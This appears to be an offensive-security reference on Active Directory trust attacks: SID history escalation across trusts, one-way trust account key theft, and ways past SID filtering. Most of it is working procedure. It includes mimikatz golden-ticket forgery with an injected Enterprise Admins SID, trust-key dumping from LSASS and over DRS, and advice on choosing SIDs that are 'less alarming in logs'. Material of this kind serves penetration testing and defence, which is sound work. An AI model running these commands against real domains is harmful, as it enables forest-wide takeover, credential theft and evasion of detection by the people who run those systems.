# AD Trusts — SID Hijacking, One-Way Trusts & SID Filtering

## SID hijacking / SID history abuse (cross-trust escalation)

> **Scope note**: SID history here is an *escalation
> primitive at the point of compromise* — using a forged ticket's extra-SID
> field to walk from a child domain into the forest root, or from one side
> of a trust to Enterprise/Domain Admins on the other, immediately after
> compromising a domain. Injecting SID history directly into an account's
> `sIDHistory` attribute for **long-term** persistent access (mimikatz
> `sid::add`) is persistence: `references/persistence-skeleton-sid.md` § SID History.

Requirements: krbtgt hash (or inter-realm key) of the source domain, and the
target domain's SID.

```powershell
# Resolve the target domain SID
Convert-NameToSid target.domain.com\krbtgt
# -> S-1-5-21-2941561648-383941485-1389968811-502
```

```bash
# or with Impacket
lookupsid.py domain/user:password@<dc_ip>
```

Replace the trailing RID (`502`, krbtgt) with `519` (Enterprise Admins) and
forge:

```powershell
kerberos::golden /user:Administrator /krbtgt:<krbtgt_hash> /domain:domain.local `
  /sid:S-1-5-21-2941561648-383941485-1389968811 /sids:<target_domain_SID>-519 /ptt
```

Whether the injected extra SID survives to the target DC depends entirely on
**SID filtering** at the crossed trust:

- **Disabled** (default within a forest) — forge with the root domain SID +
  RID 519 (Enterprise Admins); the resulting ticket grants admin on the
  trusting DC directly, enabling DCSync. For a stealthier DCSync path,
  inject "Domain Controllers" (RID 516) and "Enterprise Domain Controllers"
  (`S-1-5-9`) instead of 519 — less alarming in logs.
- **Partially enabled** ("SID filtering relaxation", commonly mislabeled
  "SID history enabled" — only RIDs < 1000 get filtered) — forge with a
  target-domain SID + any RID ≥ 1000, landing in whatever group that RID
  maps to (Exchange security groups and custom helpdesk/workstation-admin
  groups are common finds here, both often RID ≥ 1000 with real privilege).
- **Fully enabled** (the norm for standard inter-forest trusts) — all
  foreign SIDs are stripped; fall back to `## SID filtering bypass
  techniques` below or to permissions-abuse paths (delegation, DACLs) that
  don't rely on SID history at all.

A handful of SIDs are exempt from filtering even when it's fully enabled:
`S-1-5-9` (Enterprise Domain Controllers), the trust's own TDO-described
SIDs, and seven other well-known SIDs.

## One-way trust account abuse

A one-way trust (B trusts A) creates a trust account (`DOMAIN_B$`) in the trusted domain (A),
whose password is stored — cleartext and as Kerberos keys — in the TDO on the **trusting** side
(B). DA-equivalent on the trusting domain is enough to extract usable credentials on the trusted
domain, reversing the trust's direction.

```bash
# UNIX-like: tdo_dump operates remotely via DRS calls, needs the TDO GUID and the
# trusting DC's ntDSDSA GUID; returns full AES-256/AES-128 keys + NT hash
ldeep ldap -u "$USER" -p "$PASSWORD" -d "$DOMAIN" -s ldap://"$DC_IP" search "(objectClass=trustedDomain)" objectguid,distinguishedname
ldeep ldap -u "$USER" -p "$PASSWORD" -d "$DOMAIN" -s ldap://"$DC_IP" -b "CN=Configuration,DC=domain,DC=lab" search "(name=NTDS Settings)" objectguid,distinguishedname
/opt/tools/tdo_dump/venv/bin/python3 /opt/tools/tdo_dump/tdo_dump.py -u "$USER" -d "$DOMAIN" -t "$DC_HOST.$DOMAIN" -p "$PASSWORD" --tdo-guid "$TDO_GUID" --dsa-guid "$DSA_GUID"
```

```powershell
# Windows: local execution on the trusting DC as admin, via LSASS
mimikatz.exe "lsadump::trust /patch" "exit"
# Only rc4_hmac_nt (NT hash) is usable to request a TGT for the trust account —
# the AES values Mimikatz shows are inter-realm derivations, not the account's
# real AES keys.
```

The trust account name is `<TrustingDomainNetBIOS>$`. Request a TGT for it
on the trusted domain using the extracted NT hash; the trust account can't
authenticate over NTLM, so Kerberos with the recovered key/hash is required.
The resulting TGT enables authenticated recon and further attacks against
the trusted domain — full compromise of the *trusting* side is a
prerequisite, not a shortcut around it. Do not assume it holds Domain Users' rights: at the Server
2025 domain level the trust account's primary group is `External Trust Accounts`; it is still an
authenticated principal (coercion, LDAP reads). BloodHound draws the key theft as `HasTrustKeys`.

## SID filtering bypass techniques

Technique classes for getting a spoofed SID past full SID filtering (advanced/situational, mostly
requiring control of the trusted side):

- **Local-domain SID spoofing against the TDO's authorized-SID list** (patched in current
  releases): query a server's local domain SID pre-auth via `MS-LSAT`, then spoof it at the
  network layer (hooking `NetrGetForestTrustInformation`, run as SYSTEM on the trusted forest's
  DC) so it is added to the trusting domain's TDO as a legitimate child domain; a referral
  ticket forged with the spoofed SID + RID 500 then grants local admin on the target server.
  Prereqs: full control of the trusted forest plus a reachable target server in the trusting
  forest. Tooling: `getlocalsid.py` + `frida_intercept.py` + `ticketer.py`/`getftST.py`
  (forest-trust-tools; not in the image: operator-provisioned).
- **Keys container abuse** — Enterprise Domain Controllers hold `GenericAll`
  on the `Keys` container (`CN=Keys,<domain>`), the default location for key
  credential objects (gMSA-related); exploitable only if that container
  already unexpectedly holds objects.
- **DNS trust abuse**, **GPO-on-site abuse**, and **schema change attacks** (rewriting
  `defaultSecurityDescriptor` on interesting classes, or stripping the confidential flag, from
  the source domain as SYSTEM in the Configuration partition) are further bypass families —
  situational; verify current patch state before attempting live.
- **GoldenGMSA-style trust attacks** — abusing gMSA key material replicated
  across a trust to forge a child-to-parent escalation.
